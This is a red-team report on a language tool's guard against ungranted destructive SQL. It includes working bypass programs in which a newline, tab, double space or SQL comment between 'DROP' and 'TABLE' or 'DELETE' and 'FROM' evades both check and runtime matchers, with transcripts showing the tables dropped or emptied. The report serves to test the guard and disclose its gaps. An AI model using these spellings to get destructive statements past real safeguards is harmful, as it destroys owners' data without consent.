# Red-team pass 1055 — IRREVERSIBLE_NO_GRANT (DROP/destructive ops)

Binary under attack: `/home/z/my-project/metalogos-work/repo/target/debug/mlog` (black-box; no sources, tests, docs or examples were read).
Promise sheet: `/tmp/rt-pass-1055/pocs/PROMISES.md`, line attacked verbatim:

> **Irreversible actions without the owner grant** — `DROP`/destructive ops: [`IRREVERSIBLE_NO_GRANT`](examples/leak/n18_db_drop_no_grant.error)

with the sheet's framing that each pinned negative is «a program in the BLOCKING leak suite that fails `mlog check` on both execution backends», and its caveat that «the refusal classes are intraprocedural … a source that crosses a user-pattern call boundary … is not tracked».

Attack promise under test (per engagement brief): a program with destructive SQL (DROP/DELETE/TRUNCATE/ALTER forms) must be REFUSED — fail `mlog check` (exit != 0, refusal names `IRREVERSIBLE_NO_GRANT` or the builtin) **and** never execute the destructive statement at runtime.

---

## 1. Executive summary

- **26 probes** (p01–p26), every probe checked AND run on BOTH execution backends (VM default + `--reference` TW): 104 transcript files.
- **8 CAUGHT** — refused at `mlog check` with `IRREVERSIBLE_NO_GRANT` (or `SQL_DYNAMIC`), destructive statement never executed.
- **15 BYPASS**:
  - **8 with the destructive statement OBSERVED EXECUTED at runtime on BOTH backends** (p04–p11). The static check returned rc=0 on VM and TW, and the destructive SQL ran: six whitespace/comment spellings of `DROP TABLE`, one of `DELETE FROM`, through both `db_execute()` and `query()`. Five of these execute inside a pattern body — squarely inside the sheet's own «intraprocedural» promised coverage.
  - **7 check-layer only** (p17–p20, p24–p26): `mlog check` returns OK/rc=0 on both backends for destructive SQL placed outside a pattern body (top-level `entity`, `flow Main` input) or for plain `TRUNCATE`/`ALTER`/`DROP DATABASE` at top level — the sheet's framing («fails mlog check on both execution backends») is broken for these shapes, but the RUNTIME backstop refused execution on both backends (`IRREVERSIBLE_NO_GRANT_RUNTIME`), so the destructive statement never ran. p26 was refused only by SQLite's syntax error, not by any security layer.
- **3 legality probes held** (p21–p23): honest CRUD via `query()`/`db_execute()` and the granted `DROP` route via `grant_issue`+`db_execute_with_grant` stay green and execute as documented.
- **0 INCONCLUSIVE** (no probe ended in a parse error).

### The headline bypass in one sentence

`db_execute("DROP\nTABLE users")` — a newline inside the keyword pair — passes `mlog check` with rc=0 on both backends and executes at runtime on both backends: the security matchers (static and runtime) normalize letter case and trim the ends of the SQL string but do not collapse internal whitespace or strip SQL comments, while SQLite itself accepts the whitespace and comments, so the destructive statement reaches and executes against the database. The runtime gate demonstrably DOES catch the plain forms (`IRREVERSIBLE_NO_GRANT_RUNTIME` on `DROP TABLE users`, `TRUNCATE TABLE users`, `ALTER TABLE users …`), so this is a normalization gap in an otherwise-present second layer, not a missing layer.

---

## 2. Probe table

Verdict legend: CAUGHT = refused loudly, destructive statement never executed; BYPASS (exec) = promise text broken, destructive statement OBSERVED EXECUTED; BYPASS (check-only) = check returned OK/rc=0 where the promise demands refusal, but the runtime refused execution; LEGAL = probe asserts the lane must stay legal and it did; INCONCLUSIVE = parse error/unclear.

| Probe | Promise attacked | check VM / TW | run VM / TW | Verdict |
|---|---|---|---|---|
| p01_dbexec_drop_inpattern | baseline: `db_execute("DROP TABLE users")` in pattern must refuse | IRREVERSIBLE_NO_GRANT rc=1 / rc=1 | Category A refusal rc=1 / rc=1 | CAUGHT |
| p02_dbexec_destructive_forms_inpattern | DROP DATABASE / DROP INDEX / DELETE FROM / TRUNCATE / ALTER in patterns | all 5 refused rc=1 / rc=1 | Category A rc=1 / rc=1 | CAUGHT |
| p03_dbexec_obfuscation_caught_inpattern | lowercase, semicolon, quoted ident, IF EXISTS, mixed case, leading ws | all 6 refused rc=1 / rc=1 | Category A rc=1 / rc=1 | CAUGHT |
| p04_bypass_newline_dbexec | `DROP\nTABLE users` (real newline) in pattern | **OK rc=0 / rc=0** | **DROP executed** — proof SELECT dies «no such table: users» rc=1 / rc=1 | **BYPASS (exec)** |
| p05_bypass_dspace_dbexec | `DROP  TABLE users` (double space) | **OK rc=0 / rc=0** | **DROP executed** (same proof) | **BYPASS (exec)** |
| p06_bypass_tab_dbexec | `DROP\tTABLE users` (tab) | **OK rc=0 / rc=0** | **DROP executed** (same proof) | **BYPASS (exec)** |
| p07_bypass_blockcomment_dbexec | `DROP/*x*/TABLE users` | **OK rc=0 / rc=0** | **DROP executed** (same proof) | **BYPASS (exec)** |
| p08_bypass_dashcomment_dbexec | `DROP--x\nTABLE users` | **OK rc=0 / rc=0** | **DROP executed** (same proof) | **BYPASS (exec)** |
| p09_bypass_crlf_dbexec | `DROP\r\nTABLE users` | **OK rc=0 / rc=0** | **DROP executed** (same proof) | **BYPASS (exec)** |
| p10_bypass_delete_dashcomment | `DELETE--x\nFROM users` | **OK rc=0 / rc=0** | **DELETE executed silently** — `[Row {count(*): 0}]`, exit 0, no error, BOTH backends | **BYPASS (exec)** |
| p11_bypass_query_newline | same newline shape through the READ lane `query()` | **OK rc=0 / rc=0** | **DROP executed** (proof SELECT dies) rc=1 / rc=1 | **BYPASS (exec)** |
| p12_concat_dbexec_inpattern | runtime concat `"DROP"+" TABLE users"` → `db_execute` | SQL_DYNAMIC rc=1 / rc=1 | Category A rc=1 / rc=1 | CAUGHT |
| p13_concat_query_inpattern | runtime concat → `query()` | SQL_DYNAMIC rc=1 / rc=1 | rc=1 / rc=1 | CAUGHT |
| p14_concat_param_injection | piped param + `" users"` concat into `db_execute` (classic injection shape) | SQL_DYNAMIC rc=1 / rc=1 | rc=1 / rc=1 | CAUGHT |
| p15_helper_pattern_sql | helper pattern returns the destructive SQL string → sink pattern | SQL_DYNAMIC rc=1 / rc=1 | rc=1 / rc=1 | CAUGHT |
| p16_param_into_sink | literal piped into pattern whose body does `db_execute(param)` (the sheet's own declared-boundary example) | SQL_DYNAMIC rc=1 / rc=1 | rc=1 / rc=1 | CAUGHT |
| p17_toplevel_entity_dbexec | `entity a: String = db_execute("DROP TABLE users")` (outside pattern body) | **OK rc=0 / rc=0** | IRREVERSIBLE_NO_GRANT_RUNTIME rc=1 / rc=1 — never executed | BYPASS (check-only; sheet-declared boundary) |
| p18_toplevel_entity_query | `entity q: String = query("DROP TABLE users")` | **OK rc=0 / rc=0** | IRREVERSIBLE_NO_GRANT_RUNTIME rc=1 / rc=1 — never executed | BYPASS (check-only; sheet-declared boundary) |
| p19_flow_input_dbexec | `flow Main { input: String = db_execute("DROP TABLE users") -> output }` | **OK rc=0 / rc=0** | IRREVERSIBLE_NO_GRANT_RUNTIME rc=1 / rc=1 — never executed | BYPASS (check-only; sheet-declared boundary) |
| p20_flow_input_query | `flow Main { input: String = query("DROP TABLE users") -> output }` | **OK rc=0 / rc=0** | IRREVERSIBLE_NO_GRANT_RUNTIME rc=1 / rc=1 — never executed | BYPASS (check-only; sheet-declared boundary) |
| p21_honest_query_crud | CREATE/INSERT/UPDATE via `query()` must stay legal | OK rc=0 / rc=0 | `[Row {count(*): 1}]` rc=0 / rc=0 | LEGAL (holds) |
| p22_honest_dbexec_crud | CREATE/INSERT/UPDATE via `db_execute()` must stay legal | OK rc=0 / rc=0 | `[Row {count(*): 1}]` rc=0 / rc=0 | LEGAL (holds) |
| p23_grant_route_drop | `grant_issue("db:drop:junk",60,"once")` + `db_execute_with_grant` DROP must stay legal | OK rc=0 / rc=0 | `[GRANT_USE] … executed DROP TABLE junk (affected 1)`; users intact, rc=0 / rc=0 | LEGAL (holds) |
| p24_toplevel_truncate | plain `TRUNCATE TABLE users` at top level | **OK rc=0 / rc=0** | IRREVERSIBLE_NO_GRANT_RUNTIME rc=1 / rc=1 — never executed | BYPASS (check-only; runtime caught) |
| p25_toplevel_alter | plain `ALTER TABLE users DROP COLUMN id` at top level | **OK rc=0 / rc=0** | IRREVERSIBLE_NO_GRANT_RUNTIME rc=1 / rc=1 — never executed | BYPASS (check-only; runtime caught) |
| p26_toplevel_dropdb | `DROP DATABASE appdb` at top level | **OK rc=0 / rc=0** | SQLite syntax error rc=1 / rc=1 — refused by SQLite, NOT by the security gate | BYPASS (check-only; inert only because SQLite lacks the syntax) |

Tally: 8 CAUGHT · 15 BYPASS (8 with observed execution + 7 check-layer) · 3 legality holds · 0 INCONCLUSIVE.

---

## 3. Full evidence for every bypass

### 3.1 p04_bypass_newline_dbexec — destructive DROP executes, both backends, check green

Probe source (verbatim):

```
db { url: "sqlite::memory:" }

entity setup: String = db_execute("CREATE TABLE users (id INTEGER)")
entity ins: String = db_execute("INSERT INTO users VALUES (1)")

pattern Wipe(s: String) -> String {
  db_execute("DROP
TABLE users")
  let proof = query("SELECT count(*) FROM users")
  return proof
}

flow Main {
  input: String = "x" -> Wipe -> output
}
```

Observed — `mlog check` (VM default), `/tmp/rt-pass-1055/pocs/p04_bypass_newline_dbexec.check.txt`:

```
### mlog check (VM default) p04_bypass_newline_dbexec.mlog
1 warning:
  1: строка 10: [n486 types] declared-return conflict: the pattern 'Wipe' declares -> String, but its `return` produces Union (from the builtin 'query') — the language stays dynamically typed; this is a warn-only diagnostic (naryad №486)
RC=0
```

Observed — `mlog check --reference` (TW): identical, RC=0 (`p04_bypass_newline_dbexec.check.tw.txt`).

Observed — `mlog run` (VM), `p04_bypass_newline_dbexec.run.txt`:

```
### mlog run (VM default) p04_bypass_newline_dbexec.mlog
[vm/db] Connected: sqlite::memory:
error: [SQL_ERROR] query() SQL error: no such table: users
RC=1
```

Observed — `mlog run --reference` (TW), `p04_bypass_newline_dbexec.run.tw.txt`:

```
### mlog run --reference (TW) p04_bypass_newline_dbexec.mlog
mlog: reference backend (TW) — for comparison only (transitional per ADR-0197; the VM is the executor)
[db] Connected: sqlite::memory:
error: [SQL_ERROR] query() SQL error: no such table: users
RC=1
```

Evidence chain: the setup entities created `users` and inserted one row (both legal, executed first). The pattern's `db_execute("DROP\nTABLE users")` produced NO refusal of any kind on either backend. The proof SELECT — a legal read — then failed with `no such table: users`: the table existed before the pattern ran and did not exist after it, so the destructive `DROP` was parsed and executed by SQLite on BOTH backends. No `IRREVERSIBLE_NO_GRANT` anywhere, static or runtime. This is inside a pattern body — the sheet's own «intraprocedural» promised coverage.

### 3.2 p05–p09 — the same full bypass via four more spellings

Identical program shape to p04, only the destructive literal differs. All four pass check rc=0 on VM and TW and execute on VM and TW (proof SELECT dies with `no such table: users`):

- p05_bypass_dspace_dbexec — `db_execute("DROP  TABLE users")` (double space)
- p06_bypass_tab_dbexec — `db_execute("DROP\tTABLE users")` (tab escape)
- p07_bypass_blockcomment_dbexec — `db_execute("DROP/*x*/TABLE users")` (block comment)
- p08_bypass_dashcomment_dbexec — `db_execute("DROP--x\nTABLE users")` (line comment swallowing the rest of the line; the newline then resumes the statement)
- p09_bypass_crlf_dbexec — `db_execute("DROP\r\nTABLE users")` (CRLF)

Representative run transcript (VM), `p05_bypass_dspace_dbexec.run.txt` — all six in this family look the same:

```
### mlog run (VM default) p05_bypass_dspace_dbexec.mlog
[vm/db] Connected: sqlite::memory:
error: [SQL_ERROR] query() SQL error: no such table: users
RC=1
```

Static-check transcripts for the whole family: «OK rc=0» on both backends (only the n486 warn-only diagnostic). Full files: `pNN.check.txt` / `pNN.check.tw.txt` for NN = 05…09.

### 3.3 p10_bypass_delete_dashcomment — SILENT destructive execution, exit 0, no error at all

The most severe finding: the DELETE form not only executes, the program completes successfully — no error anywhere, on either backend. The setup inserts one row; the post-DELETE count of 0 proves the rows were destroyed.

Probe source (verbatim):

```
db { url: "sqlite::memory:" }

entity setup: String = db_execute("CREATE TABLE users (id INTEGER)")
entity ins: String = db_execute("INSERT INTO users VALUES (1)")

pattern Wipe(s: String) -> String {
  let pre = query("SELECT count(*) FROM users")
  db_execute("DELETE--x
FROM users")
  let post = query("SELECT count(*) FROM users")
  return post
}

flow Main {
  input: String = "x" -> Wipe -> output
}
```

Observed — `mlog run` (VM), `p10_bypass_delete_dashcomment.run.txt`:

```
### mlog run (VM default) p10_bypass_delete_dashcomment.mlog
[vm/db] Connected: sqlite::memory:
[Row {count(*): 0}]
RC=0
```

Observed — `mlog run --reference` (TW), `p10_bypass_delete_dashcomment.run.tw.txt`:

```
### mlog run --reference (TW) p10_bypass_delete_dashcomment.mlog
mlog: reference backend (TW) — for comparison only (transitional per ADR-0197; the VM is the executor)
[db] Connected: sqlite::memory:
[Row {count(*): 0}]
RC=0
```

Observed — check rc=0 on both backends (`p10_bypass_delete_dashcomment.check.txt` / `.check.tw.txt`, warn-only n486 line).

Evidence chain: one row inserted; the pattern returned `count(*) = 0` — the destructive `DELETE FROM users` executed and emptied the table, on both backends, with exit code 0 and zero security output. A destructive program that looks like a success from the outside.

### 3.4 p11_bypass_query_newline — the READ lane executes the DROP too

Same evasion through `query()`, the lane whose documented contract is «SELECT/PRAGMA and CRUD mutations only»:

```
db { url: "sqlite::memory:" }

entity setup: String = db_execute("CREATE TABLE users (id INTEGER)")
entity ins: String = db_execute("INSERT INTO users VALUES (1)")

pattern Wipe(s: String) -> String {
  let r = query("DROP
TABLE users")
  let proof = query("SELECT count(*) FROM users")
  return proof
}

flow Main {
  input: String = "x" -> Wipe -> output
}
```

check: rc=0 on VM and TW. run (VM) — `p11_bypass_query_newline.run.txt`:

```
### mlog run (VM default) p11_bypass_query_newline.mlog
[vm/db] Connected: sqlite::memory:
error: [SQL_ERROR] query() SQL error: no such table: users
RC=1
```

run --reference (TW): same `no such table: users`, RC=1. The DROP executed through the read lane on both backends; the runtime read-lane gate (`IRREVERSIBLE_NO_GRANT_RUNTIME` on `query`, observed in p18/p20 for the PLAIN form) did not fire on the newline spelling.

### 3.5 p17–p20 — destructive SQL outside a pattern body: check green on both backends, runtime backstop refuses

These shapes sit outside a pattern body — a boundary the sheet itself declares («the refusal classes are intraprocedural»). Recorded per instructions: the promise sentence «fails mlog check on both execution backends» does NOT hold for them, but the runtime layer refused on both backends, so nothing destructive executed.

- p17_toplevel_entity_dbexec: `entity a: String = db_execute("DROP TABLE users")`
- p18_toplevel_entity_query: `entity q: String = query("DROP TABLE users")`
- p19_flow_input_dbexec: `flow Main { input: String = db_execute("DROP TABLE users") -> output }`
- p20_flow_input_query: `flow Main { input: String = query("DROP TABLE users") -> output }`

Check transcripts (all four, VM and TW): `OK: no issues found.` RC=0 — e.g. `p17_toplevel_entity_dbexec.check.txt`:

```
### mlog check (VM default) p17_toplevel_entity_dbexec.mlog
OK: no issues found.
RC=0
```

Run transcripts (all four, VM and TW): refused before execution. Example, `p17_toplevel_entity_dbexec.run.txt`:

```
### mlog run (VM default) p17_toplevel_entity_dbexec.mlog
[vm/db] Connected: sqlite::memory:
[IRREVERSIBLE_NO_GRANT][audit-event] [IRREVERSIBLE_NO_GRANT_RUNTIME] db_execute: destructive SQL refused at runtime (drop users) — the grant route is db_execute_with_grant (№390, ADR-0155); deny reason class: IRREVERSIBLE_NO_GRANT
error: [IRREVERSIBLE_NO_GRANT_RUNTIME] db_execute: destructive SQL refused at runtime (drop users) — the grant route is db_execute_with_grant (№390, ADR-0155); deny reason class: IRREVERSIBLE_NO_GRANT
RC=1
```

### 3.6 p24–p26 — plain destructive forms at top level: check green, runtime layer speaks

- p24 (TRUNCATE): check OK rc=0 both backends; run refused `IRREVERSIBLE_NO_GRANT_RUNTIME … (truncate table)` on both backends. Never executed.
- p25 (ALTER): check OK rc=0 both backends; run refused `IRREVERSIBLE_NO_GRANT_RUNTIME … (alter users)` on both backends. Never executed.
- p26 (DROP DATABASE): check OK rc=0 both backends; run produced `error: [SQL_ERROR] db_execute() SQL error: near "DATABASE": syntax error in DROP DATABASE appdb at offset 5`, RC=1 — NO security-class refusal on either backend. The statement never executed, but only because SQLite does not implement `DROP DATABASE`; the security gate's runtime vocabulary missed it entirely. Against a backend that implements the syntax this would be gate-blind.

`p25_toplevel_alter.run.txt` (VM):

```
### mlog run (VM default) p25_toplevel_alter.mlog
[vm/db] Connected: sqlite::memory:
[IRREVERSIBLE_NO_GRANT][audit-event] [IRREVERSIBLE_NO_GRANT_RUNTIME] db_execute: destructive SQL refused at runtime (alter users) — the grant route is db_execute_with_grant (№390, ADR-0155); deny reason class: IRREVERSIBLE_NO_GRANT
error: [IRREVERSIBLE_NO_GRANT_RUNTIME] db_execute: destructive SQL refused at runtime (alter users) — the grant route is db_execute_with_grant (№390, ADR-0155); deny reason class: IRREVERSIBLE_NO_GRANT
RC=1
```

`p26_toplevel_dropdb.run.txt` (VM):

```
### mlog run (VM default) p26_toplevel_dropdb.mlog
[vm/db] Connected: sqlite::memory:
error: [SQL_ERROR] db_execute() SQL error: near "DATABASE": syntax error in DROP DATABASE appdb at offset 5
RC=1
```

---

## 4. Promise claims — held vs broken (verdict rides the promise text)

**BROKEN — «fails `mlog check` on both execution backends» (the pinned-negative framing):**
- Eight probes with destructive SQL (p04–p11) return rc=0 from `mlog check` on BOTH the VM and the TW (`--reference`) backend. The spellings are trivial: one whitespace character or one SQL comment between `DROP` and `TABLE` (or between `DELETE` and `FROM`). Five of the eight sit inside a pattern body, i.e. inside the intraprocedural coverage the sheet explicitly promises.
- Seven further probes with destructive SQL outside a pattern body (p17–p20, p24–p26) also return rc=0 from check on both backends. The sheet's intraprocedural caveat arguably declares this boundary, so these are recorded as check-layer breaks of the sentence while crediting the caveat.

**BROKEN — «never execute the destructive statement at runtime» (the engagement promise):**
- Observed directly, twice over, on both backends: (a) p10 — the `DELETE--x\nFROM users` program exits 0 printing `[Row {count(*): 0}]` after inserting a row: the table was emptied by the probe's destructive statement with no refusal of any kind; (b) p04–p09, p11 — the table created by the setup entities is gone when the proof SELECT runs (`no such table: users`), so the obfuscated `DROP` executed. All on BOTH the VM and the TW backend.

**HELD:**
- The plain-form static gate: `db_execute("DROP TABLE users")` and the other destructive literals inside a pattern body (DROP DATABASE, DROP INDEX, DELETE FROM, TRUNCATE, ALTER, lowercase, semicolon, quoted identifier, IF EXISTS, mixed case, leading whitespace) are all refused at check with `[IRREVERSIBLE_NO_GRANT]` on both backends (p01–p03).
- The runtime backstop: plain destructive forms refused at runtime on both backends with `IRREVERSIBLE_NO_GRANT_RUNTIME`, including shapes where check passed (top-level `db_execute`/`query`, `TRUNCATE`, `ALTER`) (p17–p20, p24, p25) — the second layer exists and works on the spellings it normalizes correctly.
- The non-literal SQL nets: runtime concatenation, parameter-concatenation injection, helper-pattern-returned SQL, and a literal piped into a sink pattern are all refused with `[SQL_DYNAMIC]` at check on both backends (p12–p16) — notably the helper-pattern and piped-parameter shapes are caught, even though the sheet declares the inter-pattern boundary untracked; SQL_DYNAMIC is a second net that holds that boundary shut for SQL strings.
- The honest lanes stay legal (p21, p22): CREATE/INSERT/UPDATE through `query()` and `db_execute()` check green and execute (count=1 returned).
- The granted destructive route stays legal (p23): `grant_issue("db:drop:junk", 60, "once")` + `db_execute_with_grant(g, "DROP TABLE junk")` runs to completion with `[GRANT_USE] … executed DROP TABLE junk (affected 1)` while the non-granted `users` table stays intact — exactly the sheet's «the grant route is the legal one».

### One-paragraph root-cause read (black-box inference, labeled as such)

Both the static matcher (check-time `IRREVERSIBLE_NO_GRANT`) and the runtime matcher (`IRREVERSIBLE_NO_GRANT_RUNTIME`) recognize a destructive literal only when its keyword pair is spelled with single ASCII spaces between tokens (they correctly fold letter case — `drop`/`DrOp` are caught — and trim string ends). They do not collapse runs of internal whitespace to a single space and do not strip SQL comments, while SQLite — the engine that actually executes the string — accepts newlines, tabs, CRLF, multiple spaces and `/*…*/`/`--` comments between tokens. Any spelling that normalizes to the same SQL for SQLite but not for the matchers crosses the gap. The matchers demonstrably DO catch the plain form at both layers, so the fix direction is to normalize (case-fold + collapse whitespace + strip comments) the SQL string before matching, in both layers, and to add `DROP DATABASE` to the runtime vocabulary rather than leaving it to SQLite's syntax error.

---

## 5. Probe inventory

26 probes + 104 transcripts + PROMISES.md live in `/tmp/rt-pass-1055/pocs/`; transcripts are `pNN_<shape>.check.txt`, `pNN_<shape>.check.tw.txt`, `pNN_<shape>.run.txt`, `pNN_<shape>.run.tw.txt` per probe. Warmup/syntax-discovery files are in `/tmp/rt-pass-1055/warmup/` (not part of the official set); the driver is `/tmp/rt-pass-1055/drive.sh`.

Probe files (pocs/):
p01_dbexec_drop_inpattern.mlog
p02_dbexec_destructive_forms_inpattern.mlog
p03_dbexec_obfuscation_caught_inpattern.mlog
p04_bypass_newline_dbexec.mlog
p05_bypass_dspace_dbexec.mlog
p06_bypass_tab_dbexec.mlog
p07_bypass_blockcomment_dbexec.mlog
p08_bypass_dashcomment_dbexec.mlog
p09_bypass_crlf_dbexec.mlog
p10_bypass_delete_dashcomment.mlog
p11_bypass_query_newline.mlog
p12_concat_dbexec_inpattern.mlog
p13_concat_query_inpattern.mlog
p14_concat_param_injection.mlog
p15_helper_pattern_sql.mlog
p16_param_into_sink.mlog
p17_toplevel_entity_dbexec.mlog
p18_toplevel_entity_query.mlog
p19_flow_input_dbexec.mlog
p20_flow_input_query.mlog
p21_honest_query_crud.mlog
p22_honest_dbexec_crud.mlog
p23_grant_route_drop.mlog
p24_toplevel_truncate.mlog
p25_toplevel_alter.mlog
p26_toplevel_dropdb.mlog

Method note: all probes use `db { url: "sqlite::memory:" }` exclusively; nothing outside `/tmp/rt-pass-1055/` was touched; no implementation sources, tests, docs or examples were read; syntax was discovered purely by probing the binary.
